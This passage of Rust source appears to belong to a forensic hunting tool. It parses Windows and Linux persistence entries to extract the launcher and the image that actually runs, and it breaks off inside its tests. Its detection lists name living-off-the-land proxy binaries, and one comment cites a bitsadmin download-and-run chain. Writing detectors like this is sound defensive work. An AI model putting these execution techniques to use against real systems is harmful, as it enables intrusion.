//! One timeline row as the hunt sees it: operating system, technique, state
//! (live, deleted, shadow copy, carved, previous version), the command that
//! actually runs, the image it points to, the folder family that image lives
//! in, the shape of its name and when the row was written.
//!
//! Everything downstream (rules, stock lists, rarity) works on this view, so
//! a Run key value, a service ImagePath, a cron line and a systemd unit are
//! compared on the same footing.

use chrono::NaiveDateTime;

use crate::event::Event;

// Where a program lives and what its name looks like (the families of folders,
// the shapes of names, the masks that make an entry read the same on every
// machine) is the huntscale crate's, shared with the other tools.
pub use huntscale::paths::{classify_name, expand_windows_path, linux_family, windows_family, DirFamily, NameClass, Os};
use huntscale::paths::{ext_of, file_name_of, mask_between, mask_guids, mask_sids, mask_versions};

/// How the row reached the timeline.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum State {
    Live,
    Deleted,
    RemovedSinceVss,
    Carved,
    PreviousVersion,
    /// An event log says it was installed; the system does not have it.
    Logged,
}

impl State {
    pub fn label(self) -> &'static str {
        match self {
            State::Live => "live",
            State::Deleted => "deleted",
            State::RemovedSinceVss => "removed since VSS",
            State::Carved => "carved",
            State::PreviousVersion => "previous version",
            State::Logged => "in the event log, not on the system",
        }
    }
}

/// The normalised row.
#[derive(Debug, Clone)]
pub struct Row {
    /// Position in the timeline, so verdicts line up with events.
    pub index: usize,
    pub host: String,
    pub os: Os,
    /// Technique part of the artifact, state prefixes removed:
    /// `registry_run_key`, `windows_service`, `cron:system_job`, `ssh:authorized_key`.
    pub technique: String,
    pub state: State,
    /// The `commandline` column as written, lowercase (Linux rows carry a description around the command).
    pub raw_lower: String,
    /// What actually runs (for Linux rows, extracted from the descriptive text).
    pub command: String,
    pub command_lower: String,
    /// Launcher when the command goes through one (`rundll32.exe`, `powershell.exe`, `sh -c`), lowercase name.
    pub launcher: String,
    /// Full path of the effective image, lowercase, environment variables expanded.
    pub image: String,
    /// File name of the image, lowercase.
    pub image_name: String,
    /// Extension of the image with the dot, lowercase (`.exe`, `.sh`), empty when none.
    pub image_ext: String,
    pub family: DirFamily,
    pub name_class: NameClass,
    /// Where the row was found (`source_file`), lowercase.
    pub location: String,
    pub user: String,
    pub ts: Option<NaiveDateTime>,
    /// Host-independent identity used for fleet prevalence and known-good matching.
    pub canon: String,
}

const STATE_PREFIXES: &[(&str, State)] = &[
    ("carved:deleted:", State::Carved),
    ("carved:", State::Carved),
    ("removed_since_vss:", State::RemovedSinceVss),
    ("deleted:", State::Deleted),
    ("previous_version:", State::PreviousVersion),
    ("logged:", State::Logged),
];

/// Split `windows:persistence:carved:deleted:registry_run_key` into
/// (Windows, Carved, `registry_run_key`).
pub fn split_artifact(artifact: &str) -> (Os, State, String) {
    let a = artifact.trim();
    let (os, rest) = if let Some(r) = a.strip_prefix("windows:persistence:") {
        (Os::Windows, r)
    } else if let Some(r) = a.strip_prefix("windows:") {
        (Os::Windows, r)
    } else if let Some(r) = a.strip_prefix("linux:") {
        (Os::Linux, r)
    } else {
        (Os::Unknown, a)
    };
    let mut state = State::Live;
    let mut rest = rest;
    for (prefix, st) in STATE_PREFIXES {
        if let Some(r) = rest.strip_prefix(prefix) {
            state = *st;
            rest = r;
            break;
        }
    }
    (os, state, rest.to_string())
}

/// Parse a timeline timestamp; the Linux parsers' epoch placeholder counts as none.
pub fn parse_timestamp(s: &str) -> Option<NaiveDateTime> {
    let t = s.trim();
    if t.is_empty() || t.starts_with("1970-01-01") || t.starts_with("1601-01-01") {
        return None;
    }
    for f in ["%Y-%m-%d %H:%M:%S%.f", "%Y-%m-%d %H:%M:%S", "%Y-%m-%dT%H:%M:%S%.f", "%Y-%m-%dT%H:%M:%S"] {
        if let Ok(dt) = NaiveDateTime::parse_from_str(t.trim_end_matches('Z'), f) {
            return Some(dt);
        }
    }
    None
}

// ───────────────────────── Windows image extraction ─────────────────────────

const EXECUTABLE_EXTENSIONS: &[&str] = &[
    ".exe", ".dll", ".bat", ".cmd", ".ps1", ".vbs", ".vbe", ".js", ".jse", ".wsf", ".wsh", ".scr", ".com", ".msi", ".ocx", ".sys", ".cpl",
    ".hta", ".pif", ".lnk", ".py", ".pyw", ".sh", ".jar", ".msc", ".inf", ".reg", ".sct", ".xml", ".txt", ".dat", ".bin", ".tmp", ".log",
];

/// Programs that run something else named on their command line.
const WINDOWS_LAUNCHERS: &[&str] = &[
    "rundll32.exe", "rundll32", "regsvr32.exe", "regsvr32", "mshta.exe", "mshta", "wscript.exe", "wscript", "cscript.exe", "cscript",
    "powershell.exe", "powershell", "pwsh.exe", "pwsh", "cmd.exe", "cmd", "msiexec.exe", "msiexec", "installutil.exe", "regasm.exe",
    "regsvcs.exe", "msbuild.exe", "python.exe", "pythonw.exe", "python", "java.exe", "javaw.exe", "node.exe", "wmic.exe", "forfiles.exe",
    "conhost.exe", "explorer.exe", "start",
    // (the signed binaries that run a file somebody else wrote, `rules::PROXY_BINARIES`, with and without `.exe`)
    "installutil", "regasm", "regsvcs", "msbuild", "forfiles", "cmstp.exe", "cmstp", "odbcconf.exe", "odbcconf", "pcalua.exe", "pcalua",
    "msxsl.exe", "msxsl",
    // (`ftp -s:file` runs the commands of that file)
    "ftp.exe", "ftp",
];

/// What `cmd` does by itself, and the tools that only read, move or list what
/// they are given: after `cmd /c` their arguments are data, not what runs.
/// `cmd /c del /q C:\Windows\Temp\*.tmp` runs nothing from `Temp`, `cmd /c net
/// use Z: \\srv\share` nothing from the share, `cmd /c echo %date% >>
/// C:\logs\boot.log` does not run a log.
const CMD_DATA_COMMANDS: &[&str] = &[
    "del", "erase", "echo", "copy", "move", "type", "set", "rd", "rmdir", "md", "mkdir", "ren", "rename", "cd", "chdir", "pushd", "popd", "dir",
    "title", "rem", "cls", "ver", "vol", "pause", "exit", "color", "date", "time", "net", "net1", "xcopy", "robocopy", "attrib", "icacls",
    "takeown", "find", "findstr", "sort", "more", "ping", "timeout",
];

/// `C:\PROGRA~1`, `C:\PROGRA~2` and `C:\PROGRA~3` are the short (8.3) names of
/// `Program Files`, `Program Files (x86)` and `ProgramData` on a 64-bit
/// Windows, and old installers write them: `C:\PROGRA~2\MICROS~1\Office14\GROOVEEX.DLL`.
/// The folder is read by its long name, so such a path is in the family it is in.
pub fn long_program_folders(image: &str) -> String {
    let mut parts = image.splitn(3, '\\');
    let (Some(drive), Some(folder)) = (parts.next(), parts.next()) else { return image.to_string() };
    if !(drive.len() == 2 && drive.ends_with(':')) {
        return image.to_string();
    }
    let long = match folder.to_ascii_lowercase().as_str() {
        "progra~1" => "program files",
        "progra~2" => "program files (x86)",
        "progra~3" => "programdata",
        _ => return image.to_string(),
    };
    match parts.next() {
        Some(rest) => format!("{drive}\\{long}\\{rest}"),
        None => format!("{drive}\\{long}"),
    }
}

/// First path-like token of a Windows command line (quoted path, or the text up to
/// the first executable extension, or the first whitespace token) and the rest.
fn first_token_windows(cmd: &str) -> (String, String) {
    let v = cmd.trim_start();
    if v.is_empty() {
        return (String::new(), String::new());
    }
    if let Some(stripped) = v.strip_prefix('"') {
        if let Some(end) = stripped.find('"') {
            return (stripped[..end].to_string(), stripped[end + 1..].to_string());
        }
        return (stripped.to_string(), String::new());
    }
    // ASCII lowercase keeps every byte where it was: offsets found in `lower` are
    // used on `v` and the other way round (a full lowercase moves them: `İ` grows)
    let lower = v.to_ascii_lowercase();
    let mut best: Option<usize> = None;
    for ext in EXECUTABLE_EXTENSIONS {
        let mut from = 0;
        while let Some(pos) = lower[from..].find(ext) {
            let end = from + pos + ext.len();
            let boundary = lower[end..].chars().next().map(|c| c.is_whitespace() || c == '"' || c == ',' || c == '\'').unwrap_or(true);
            if boundary && best.is_none_or(|b| end < b) {
                best = Some(end);
            }
            from = end;
        }
    }
    let ws_end = v.find(char::is_whitespace).unwrap_or(v.len());
    let first = &lower[..ws_end];
    // `cmd /c "C:\x\y.exe"`, `powershell -f C:\a.ps1`: the first word is a bare
    // program, not the start of a path with spaces
    let is_switch = first.starts_with('/') || first.starts_with('-');
    let bare_first = is_switch || (!first.contains('\\') && !first.contains(':') && (WINDOWS_LAUNCHERS.contains(&first) || !first.contains('.')));
    match best {
        Some(end) if lower.is_char_boundary(end) && !(bare_first && end > ws_end) => (v[..end].to_string(), v[end..].to_string()),
        _ => (v[..ws_end].to_string(), v[ws_end..].to_string()),
    }
}

struct Extracted {
    launcher: String,
    image: String,
}

fn extract_windows(cmd: &str) -> Extracted {
    let (head, rest) = first_token_windows(cmd);
    let head_exp = expand_windows_path(&head);
    let head_name = file_name_of(&head_exp, &['\\']);
    let is_launcher = WINDOWS_LAUNCHERS.contains(&head_name.as_str());
    if !is_launcher {
        return Extracted { launcher: String::new(), image: head_exp };
    }
    // `cmd /c start "" "C:\x\y.exe"`, `rundll32 C:\x\y.dll,Entry`, `powershell -f C:\x\y.ps1`
    let mut tail = rest;
    let is_cmd = |name: &str| matches!(name, "cmd" | "cmd.exe");
    // the launcher whose arguments are being read: the first, then any it starts
    let mut under_cmd = is_cmd(&head_name);
    let mut reading = head_name.clone();
    // (`forfiles /p dir /m mask /c "command"`: what runs is after `/c`, the folder and the mask are where it looks)
    let forfiles_command = if matches!(head_name.as_str(), "forfiles" | "forfiles.exe") { tail.to_ascii_lowercase().find(" /c ") } else { None };
    if let Some(at) = forfiles_command {
        tail = tail[at + 4..].trim().trim_matches('"').to_string();
    }
    let mut hops = 0;
    loop {
        let t = tail.trim_start().to_string();
        if t.is_empty() || hops > 64 {
            break;
        }
        hops += 1;
        let (tok, rest2) = first_token_windows(&t);
        if tok.starts_with('/') || tok.starts_with('-') {
            // (`ftp -s:C:\x\f.txt`: the switch carries the file whose commands are run)
            if matches!(reading.as_str(), "ftp" | "ftp.exe") && tok.get(..3).is_some_and(|s| s.eq_ignore_ascii_case("-s:")) && tok.len() > 3 {
                return Extracted { launcher: head_name, image: expand_windows_path(tok[3..].trim_matches('"')) };
            }
            // a switch, not a file
            if rest2.len() >= t.len() {
                break;
            }
            tail = rest2;
            continue;
        }
        if under_cmd {
            let bare = |word: &str| !word.is_empty() && !word.contains(['\\', ':', '.']);
            // `cmd /c "bitsadmin /transfer … & %TEMP%\a.exe"`: a quoted text that starts with
            // a bare word is a command line, not one path with spaces: read word by word
            if t.starts_with('"') && tok.contains(char::is_whitespace) && bare(tok.split_whitespace().next().unwrap_or("")) {
                tail = format!("{tok} {rest2}");
                continue;
            }
            // the first word that is neither a switch nor a launcher is the command:
            // what follows one that runs nothing is its data, up to the next command
            let word = tok.trim_start_matches('@').to_ascii_lowercase();
            if CMD_DATA_COMMANDS.contains(&word.as_str()) {
                match rest2.find(['&', '|']) {
                    Some(at) => {
                        tail = rest2[at..].trim_start_matches(['&', '|']).to_string();
                        continue;
                    }
                    None => break,
                }
            }
        }
        // (`odbcconf /a {REGSVR C:\x\y.dll}`: the braces are odbcconf's, not the file's)
        let tok = if reading.starts_with("odbcconf") { tok.trim_matches(['{', '}']).to_string() } else { tok };
        let tok_exp = expand_windows_path(&tok);
        let tok_name = file_name_of(&tok_exp, &['\\']);
        let looks_like_file = tok_exp.contains('\\') || !ext_of(&tok_name).is_empty();
        let is_nested_launcher = WINDOWS_LAUNCHERS.contains(&tok_name.as_str());
        if looks_like_file && !is_nested_launcher && !tok_exp.is_empty() {
            return Extracted { launcher: head_name, image: tok_exp };
        }
        if is_nested_launcher {
            under_cmd = is_cmd(&tok_name);
            reading = tok_name;
        }
        if rest2.len() >= t.len() {
            break;
        }
        tail = rest2;
    }
    Extracted { launcher: head_name, image: head_exp }
}

// ───────────────────────── Linux command extraction ─────────────────────────

/// Pull the command out of the descriptive `commandline` the Linux parsers write.
pub fn linux_command_of(commandline: &str) -> String {
    let c = commandline.trim();
    if let Some(r) = c.strip_prefix("Systemd Unit: ") {
        if let Some(i) = r.find(", Exec: ") {
            return r[i + 8..].trim_end_matches(')').trim().to_string();
        }
        return r.to_string();
    }
    // (`System Cron: cmd`, and `System Cron * * * * *: cmd` for a job of every minute)
    if let Some(r) = c.strip_prefix("System Cron") {
        let r = r.split_once(": ").map(|x| x.1).unwrap_or(r);
        if let Some(i) = r.rfind(" (File: ") {
            return r[..i].trim().to_string();
        }
        return r.to_string();
    }
    if let Some(r) = c.strip_prefix("Systemd Timer: ") {
        let r = r.split(" -> ").nth(1).unwrap_or(r);
        return r.split(" (").next().unwrap_or(r).trim().to_string();
    }
    if let Some(r) = c.strip_prefix("XDG Autostart: ") {
        if let Some(i) = r.rfind(" -> ") {
            return r[i + 4..].trim().to_string();
        }
        return r.to_string();
    }
    if let Some(r) = c.strip_prefix("Kernel Auto-load Module: ") {
        return r.split(" (File: ").next().unwrap_or(r).trim().to_string();
    }
    if let Some(r) = c.strip_prefix("Modprobe Install Hook") {
        let after = r.find("]: ").map(|i| &r[i + 3..]).unwrap_or(r);
        // `install <module> <command>`
        let mut it = after.splitn(3, char::is_whitespace);
        return match (it.next(), it.next(), it.next()) {
            (Some("install"), Some(_), Some(cmd)) => cmd.trim().to_string(),
            _ => after.trim().to_string(),
        };
    }
    if let Some(r) = c.strip_prefix("Anacron") {
        if let Some(i) = r.find("): ") {
            return r[i + 3..].trim().to_string();
        }
        return r.trim().to_string();
    }
    if let Some(r) = c.strip_prefix("APT Hook") {
        let after = r.find("]: ").map(|i| &r[i + 3..]).unwrap_or(r);
        if let Some(q) = after.find('"') {
            let body = &after[q + 1..];
            if let Some(e) = body.find('"') {
                return body[..e].trim().to_string();
            }
        }
        return after.trim().to_string();
    }
    if let Some(r) = c.strip_prefix("Udev") {
        let after = r.find("]: ").map(|i| &r[i + 3..]).unwrap_or(r);
        // RUN+="/path args"
        if let Some(i) = after.find("RUN") {
            let s = &after[i..];
            if let Some(q) = s.find('"') {
                let body = &s[q + 1..];
                return body.split('"').next().unwrap_or(body).trim().to_string();
            }
        }
        return after.trim().to_string();
    }
    for prefix in [
        "User Cron ",
        "rc.local ",
        "Sudoers Defaults ",
        "Sudoers ",
        "PAM Bypass ",
        "PAM Rogue Module ",
        "PAM ",
        "sshd_config ",
        "Systemd Activation ",
    ] {
        if let Some(r) = c.strip_prefix(prefix) {
            if let Some(i) = r.find("]: ") {
                return r[i + 3..].trim().to_string();
            }
            if let Some(i) = r.find(": ") {
                return r[i + 2..].trim().to_string();
            }
            return r.trim().to_string();
        }
    }
    for prefix in ["Preloaded Dynamic Library: ", "Executing Binary Link: ", "Periodic Cron Script: ", "Systemd Generator Executable: ", "User Cron: "] {
        if let Some(r) = c.strip_prefix(prefix) {
            return r.trim().to_string();
        }
    }
    // profiles: `<file> [line n]: <text>`; anything else: text after the first `: `
    if let Some(i) = c.find("]: ") {
        return c[i + 3..].trim().to_string();
    }
    if let Some(i) = c.find(": ") {
        return c[i + 2..].trim().to_string();
    }
    c.to_string()
}

const LINUX_SHELLS: &[&str] = &["sh", "bash", "dash", "zsh", "ksh", "busybox"];
const LINUX_WRAPPERS: &[&str] = &["nohup", "setsid", "sudo", "env", "nice", "ionice", "timeout", "exec", "flock", "chronic", "stdbuf", "xargs", "su"];

/// Peel systemd prefixes, `cd x &&`, `VAR=value`, wrappers (`nohup`, `env`...)
/// and `sh -c "..."` off a command. Returns (launcher, effective command).
fn strip_shell_wrappers(cmd: &str) -> (String, String) {
    let mut s: &str = cmd.trim();
    let mut launcher = String::new();
    // (`@reboot cmd` in a crontab of the system: the word is when, not what)
    for when in ["@reboot ", "@hourly ", "@daily ", "@weekly ", "@monthly ", "@yearly ", "@annually ", "@midnight "] {
        if let Some(r) = s.strip_prefix(when) {
            s = r.trim_start();
            break;
        }
    }
    while let Some(r) = s.strip_prefix(['-', '@', '+', '!', ':']) {
        s = r.trim_start();
    }
    if s.starts_with("cd ") {
        if let Some(i) = s.find("&&") {
            s = s[i + 2..].trim_start();
        }
    }
    let mut hops = 0;
    loop {
        hops += 1;
        if hops > 32 {
            break;
        }
        let (tok, rest_at) = token_and_rest(s);
        let name = file_name_of(&tok, &['/']);
        let rest = s[rest_at..].trim_start();
        if !tok.starts_with('/') && tok.contains('=') && !tok.starts_with('-') {
            // VAR=value prefix
            if rest.is_empty() {
                break;
            }
            s = rest;
            continue;
        }
        if LINUX_WRAPPERS.contains(&name.as_str()) {
            if launcher.is_empty() {
                launcher = name.clone();
            }
            let mut r = rest;
            let skip_word = |r: &str| -> usize { r.find(char::is_whitespace).unwrap_or(r.len()) };
            while r.starts_with('-') {
                let end = skip_word(r);
                let option = &r[..end];
                r = r[end..].trim_start();
                // an option given its value as the next word: `nice -n 19`, `sudo -u www-data`
                let takes_value = matches!(
                    (name.as_str(), option),
                    ("nice", "-n") | ("ionice", "-c" | "-n" | "-p") | ("sudo", "-u" | "-g" | "-h" | "-p" | "-r" | "-t" | "-C") | ("timeout", "-s" | "-k") | ("stdbuf", "-i" | "-o" | "-e") | ("env", "-u" | "-C") | ("xargs", "-n" | "-P" | "-I" | "-L" | "-d") | ("flock", "-w" | "-E") | ("su", "-s" | "-g")
                );
                if takes_value {
                    r = r[skip_word(r)..].trim_start();
                }
            }
            // what a wrapper is given before the command: how long, the file it locks
            if matches!(name.as_str(), "timeout" | "flock") && !r.is_empty() {
                r = r[skip_word(r)..].trim_start();
                if let Some(body) = r.strip_prefix("-c ") {
                    r = body.trim_start().trim_matches(|c| c == '"' || c == '\'');
                }
            }
            if r.is_empty() {
                break;
            }
            s = r;
            continue;
        }
        // `python3 /dev/shm/a.py`: what runs is the script, as with `sh script`
        let interpreter = matches!(name.as_str(), "perl" | "php" | "ruby" | "node" | "nodejs" | "lua") || (name.starts_with("python") && name[6..].bytes().all(|b| b.is_ascii_digit() || b == b'.'));
        if interpreter && !rest.is_empty() && !rest.starts_with('-') {
            launcher = name.clone();
            s = rest;
            continue;
        }
        if LINUX_SHELLS.contains(&name.as_str()) {
            if let Some(after) = rest.strip_prefix("-lc").or_else(|| rest.strip_prefix("-ic")).or_else(|| rest.strip_prefix("-c")) {
                launcher = name.clone();
                let body = after.trim_start();
                let body = match body.chars().next() {
                    Some(q @ ('"' | '\'')) => {
                        let inner = &body[1..];
                        inner.find(q).map(|i| &inner[..i]).unwrap_or(inner)
                    }
                    _ => body,
                };
                let body = body.trim();
                if body.is_empty() {
                    break;
                }
                s = body;
                continue;
            }
            if !rest.is_empty() && !rest.starts_with('-') {
                // `sh /path/script.sh`
                launcher = name.clone();
                s = rest;
                continue;
            }
        }
        break;
    }
    (launcher, s.to_string())
}

/// First token of `s` and the offset where the rest begins.
fn token_and_rest(s: &str) -> (String, usize) {
    let lead = s.len() - s.trim_start().len();
    let v = &s[lead..];
    if v.is_empty() {
        return (String::new(), s.len());
    }
    if let Some((inner, ch)) = v.strip_prefix('"').map(|r| (r, '"')).or_else(|| v.strip_prefix('\'').map(|r| (r, '\''))) {
        return match inner.find(ch) {
            Some(end) => (inner[..end].to_string(), lead + 1 + end + 1),
            None => (inner.to_string(), s.len()),
        };
    }
    let end = v.find(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&')).unwrap_or(v.len());
    (v[..end].to_string(), lead + end)
}

fn first_token_linux(s: &str) -> (String, String) {
    let v = s.trim_start();
    if v.is_empty() {
        return (String::new(), String::new());
    }
    if let Some((inner, ch)) = v.strip_prefix('"').map(|r| (r, '"')).or_else(|| v.strip_prefix('\'').map(|r| (r, '\''))) {
        if let Some(end) = inner.find(ch) {
            return (inner[..end].to_string(), inner[end + 1..].to_string());
        }
        return (inner.to_string(), String::new());
    }
    let end = v.find(|c: char| c.is_whitespace() || matches!(c, ';' | '|' | '&')).unwrap_or(v.len());
    (v[..end].to_string(), v[end..].to_string())
}

fn extract_linux(cmd: &str) -> Extracted {
    let (launcher, eff) = strip_shell_wrappers(cmd);
    let (tok, _) = first_token_linux(&eff);
    Extracted { launcher, image: tok }
}

// ───────────────────────── canonical identity ───────────────────────────────

/// Host-independent identity of a row: technique plus the command with user
/// names, SIDs, GUIDs and drive letters neutralised. Two hosts with the same
/// Run key value written for different users share one canon.
pub fn canonical(os: Os, technique: &str, command_lower: &str) -> String {
    let mut c = command_lower.to_string();
    if os == Os::Windows {
        c = expand_windows_path(&c);
        c = mask_between(&c, "\\users\\", '\\', "<user>");
        c = mask_between(&c, "\\documents and settings\\", '\\', "<user>");
        if c.len() >= 2 && c.as_bytes()[1] == b':' {
            c.replace_range(0..1, "c");
        }
    } else {
        c = mask_between(&c, "/home/", '/', "<user>");
    }
    c = mask_sids(&c);
    c = mask_guids(&c);
    if os == Os::Windows {
        c = mask_versions(&c);
    }
    format!("{}|{}", technique, c.split_whitespace().collect::<Vec<_>>().join(" "))
}

/// Build the hunt's view of one event.
/// Techniques whose rows are written `{CLSID} -> C:\path\x.dll` or
/// `name = {CLSID} -> dll`: what loads is after the arrow.
// (a handler of IIS: `*.aspx -> System.Web.UI.PageHandlerFactory`, the requests and what answers them)
const ARROW_TECHNIQUES: &[&str] = &["shell_extension___bho", "credential_provider", "com_treatas_redirect", "shellserviceobjectdelayload", "iis_handler"];

fn what_loads<'a>(technique: &str, command: &'a str) -> &'a str {
    if ARROW_TECHNIQUES.contains(&technique) {
        command.rsplit_once(" -> ").map(|x| x.1.trim()).filter(|dll| !dll.is_empty()).unwrap_or(command)
    } else {
        command
    }
}

pub fn normalize(index: usize, e: &Event) -> Row {
    let (os, state, technique) = split_artifact(&e.artifact);
    let raw = e.commandline.as_deref().unwrap_or("");
    let command = match os {
        Os::Linux => linux_command_of(raw),
        _ => raw.trim().to_string(),
    };
    let command_lower = command.to_lowercase();
    let ex = match os {
        Os::Linux => extract_linux(&command),
        // (`%COMSPEC% /c x`: the variable is the command interpreter, a launcher like any other)
        _ if command_lower.contains("%comspec%") => extract_windows(&command_lower.replace("%comspec%", "c:\\windows\\system32\\cmd.exe")),
        _ => extract_windows(what_loads(&technique, &command)),
    };
    let (image, family, image_name) = match os {
        Os::Linux => {
            // (`//bin/dbus-daemon`, as a unit of Ubuntu 14.04 has it, is `/bin/dbus-daemon`)
            let mut image = ex.image.clone();
            while image.contains("//") {
                image = image.replace("//", "/");
            }
            let name = file_name_of(&image, &['/']);
            let family = linux_family(&image);
            (image, family, name)
        }
        _ => {
            // (`C:\PROGRA~2\…` is `C:\Program Files (x86)\…`)
            let image = long_program_folders(&ex.image);
            let name = file_name_of(&image, &['\\']);
            // (a folder given alone, with spaces and no file in it, is cut at its first
            // space: when what is left names no file, the whole of it is asked too)
            let whole = command_lower.trim().trim_matches('"');
            let family = if ext_of(&name).is_empty() && in_defender_folder(whole) { DirFamily::ProgramFiles } else { windows_image_family(&image) };
            (image, family, name)
        }
    };
    let image_ext = ext_of(&image_name);
    let name_class = classify_name(&image_name);
    let canon = canonical(os, &technique, &command_lower);
    // A TaskCache row whose task XML is not in the evidence carries the task's
    // path (`\Microsoft\Windows\X\Y`), not a command: nothing is known to run,
    // so no rule reads it as one. The identity keeps the path.
    let bare_task = os == Os::Windows && technique == "scheduled_task" && command.starts_with('\\') && image_ext.is_empty();
    // A row of what the volume says of a file that is gone (its name in the change
    // journal, in a deleted record with no content, in the slack of an index)
    // carries the path of that file, a task or a Startup entry: what it ran is
    // not known, and the folder it was in is where such files are, not where a
    // program was run from.
    // (so is what the journal of an ext4 volume says of a file of a persistence
    // location that was deleted or written over: a path, a size and a time)
    let file_trace = e.source_file.contains(crate::windows::traces::TRACES_FILE) || e.source_file.ends_with(crate::carve::mft::NAME_ONLY_NOTE) || (os == Os::Linux && technique == "file");
    let (command, command_lower, image, image_name, image_ext, family, name_class) = if bare_task || file_trace {
        (String::new(), String::new(), String::new(), String::new(), String::new(), DirFamily::Bare, classify_name(""))
    } else {
        (command, command_lower, image, image_name, image_ext, family, name_class)
    };
    Row {
        index,
        host: e.computer.clone(),
        os,
        technique,
        state,
        raw_lower: raw.to_lowercase(),
        command,
        command_lower,
        launcher: ex.launcher.to_lowercase(),
        image,
        image_name,
        image_ext,
        family,
        name_class,
        location: e.source_file.to_lowercase(),
        user: e.target_username.clone(),
        ts: parse_timestamp(&e.timestamp),
        canon,
    }
}

/// The folders Windows Defender keeps its engine and its signatures in:
/// `ProgramData\Microsoft\Windows Defender\Platform\<version>` and
/// `...\Definition Updates\<set>`. They are under `ProgramData`, where
/// anybody may make a folder, but these are the system's and administrators'
/// to write: what runs from them is not running from a folder a user can
/// write to.
pub fn in_defender_folder(image: &str) -> bool {
    let p = image.to_lowercase().replace('/', "\\");
    let Some(rest) = p.get(2..).filter(|_| p.as_bytes().get(1) == Some(&b':')) else { return false };
    let Some(below) = rest.strip_prefix("\\programdata\\microsoft\\windows defender\\") else { return false };
    // a version folder and a file in it, or deeper; a set of signatures or what is in it
    let (below, least) = match (below.strip_prefix("platform\\"), below.strip_prefix("definition updates\\")) {
        (Some(b), _) => (b, 2),
        (_, Some(b)) => (b, 1),
        _ => return false,
    };
    // (never a way back out)
    let parts: Vec<&str> = below.split('\\').collect();
    parts.len() >= least && parts.iter().all(|c| !c.is_empty() && *c != ".." && *c != ".")
}

/// The family of the folder a Windows image is in, as the rules read it:
/// [`windows_family`], and Defender's own folder as an installed program's.
pub fn windows_image_family(image: &str) -> DirFamily {
    if in_defender_folder(image) {
        DirFamily::ProgramFiles
    } else {
        windows_family(image)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The name of a deleted task file is not a command run from the Tasks folder.
    #[test]
    fn a_file_trace_is_not_read_as_a_command() {
        let trace = Event {
            timestamp: "2026-11-10 08:33:31.252".into(),
            computer: "SRV".into(),
            artifact: "windows:persistence:deleted:scheduled_task__xml_".into(),
            target_username: "System".into(),
            subject_username: "System".into(),
            processname: "Evil Task".into(),
            commandline: Some("\\Windows\\System32\\Tasks\\Evil Task".into()),
            source_file: "partition_0.traces\\faramir_traces.json:file deleted, change journal; created 2026-11-10 08:33:16.175".into(),
            confidence: "high".into(),
            recovered_from: "usn:0x22a7d6f0".into(),
            ..Default::default()
        };
        let r = normalize(0, &trace);
        assert_eq!((r.state, r.technique.as_str()), (State::Deleted, "scheduled_task__xml_"));
        assert!(r.image.is_empty() && r.command.is_empty() && r.image_ext.is_empty());
        assert_eq!(r.family, DirFamily::Bare);
        assert!(r.raw_lower.contains("evil task"), "the name is still what the row is known by");
        // the same text read from a task file that was recovered is a command line
        let parsed = Event { commandline: Some("C:\\Windows\\Temp\\evil.exe -q".into()), source_file: "partition_0.traces\\77\\Windows\\System32\\Tasks\\Evil Task".into(), ..trace.clone() };
        let r = normalize(0, &parsed);
        assert!(r.image.ends_with("evil.exe") && r.image_ext == ".exe");
    }

    #[test]
    fn artifact_split() {
        assert_eq!(split_artifact("windows:persistence:registry_run_key"), (Os::Windows, State::Live, "registry_run_key".into()));
        assert_eq!(split_artifact("windows:persistence:carved:deleted:windows_service"), (Os::Windows, State::Carved, "windows_service".into()));
        assert_eq!(split_artifact("windows:persistence:removed_since_vss:x"), (Os::Windows, State::RemovedSinceVss, "x".into()));
        assert_eq!(split_artifact("linux:deleted:cron:system_job"), (Os::Linux, State::Deleted, "cron:system_job".into()));
        assert_eq!(split_artifact("linux:previous_version:sudoers:nopasswd"), (Os::Linux, State::PreviousVersion, "sudoers:nopasswd".into()));
        assert_eq!(split_artifact("windows:persistence:logged:windows_service"), (Os::Windows, State::Logged, "windows_service".into()));
        assert_eq!(split_artifact("mac:launchd").0, Os::Unknown);
    }

    #[test]
    fn defenders_own_folder_is_not_a_users() {
        let own = "c:\\programdata\\microsoft\\windows defender\\platform\\4.18.26100.4-0\\mpcmdrun.exe";
        assert!(in_defender_folder(own) && in_defender_folder(&own.to_uppercase()));
        for signatures in ["c:\\programdata\\microsoft\\windows defender\\definition updates\\{87759a9a-a38c-48e7-bc44-8ca3197ba45a}\\mpengine.dll", "C:\\ProgramData\\Microsoft\\Windows Defender\\Definition Updates\\{87759A9A-A38C-48E7-BC44-8CA3197BA45A}", "c:\\programdata\\microsoft\\windows defender\\definition updates\\default\\mpasbase.vdm"] {
            assert!(in_defender_folder(signatures), "{signatures}");
            assert_eq!(windows_image_family(signatures), DirFamily::ProgramFiles);
        }
        assert!(in_defender_folder("d:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.1-0\\x86\\MpCmdRun.exe"));
        assert_eq!(windows_image_family(own), DirFamily::ProgramFiles);
        assert!(!windows_image_family(own).is_user_writable());
        // what is not that folder is read as before
        for other in [
            "c:\\programdata\\microsoft\\windows defender\\platform\\x.exe",
            "c:\\programdata\\microsoft\\windows defender\\x.exe",
            "c:\\programdata\\microsoft\\windows defender\\definition updates\\",
            "c:\\programdata\\microsoft\\windows defender\\definition updates",
            "c:\\programdata\\microsoft\\windows defender\\definition updates\\..\\..\\x.exe",
            "c:\\programdata\\microsoft\\windows defender\\definition updates 2\\x\\y.exe",
            "c:\\programdata\\microsoft\\windows defender\\scans\\x\\y.exe",
            "c:\\programdata\\microsoft\\windows defender\\platform\\4.18\\..\\..\\..\\..\\x.exe",
            "c:\\programdata\\windows defender\\platform\\4.18\\x.exe",
            "c:\\users\\bob\\programdata\\microsoft\\windows defender\\platform\\4.18\\x.exe",
            "\\programdata\\microsoft\\windows defender\\platform\\4.18\\x.exe",
            "c:\\programdata\\a\\b.exe",
            "",
        ] {
            assert!(!in_defender_folder(other), "{other}");
            assert_eq!(windows_image_family(other), windows_family(other), "{other}");
        }
        // through the rules: a task of SYSTEM from it is not one from a folder users write to
        let row = |cmd: &str| normalize(0, &crate::event::Event { artifact: "windows:persistence:deleted:scheduled_task".into(), commandline: Some(cmd.into()), subject_username: "System".into(), target_username: "System".into(), ..Default::default() });
        let ids = |cmd: &str| crate::hunt::rules::matching(&row(cmd)).iter().map(|r| r.id).collect::<Vec<_>>();
        let there = ids("C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.26100.4-0\\MpCmdRun.exe");
        assert!(!there.contains(&"H1015") && !there.contains(&"H3002"), "{there:?}");
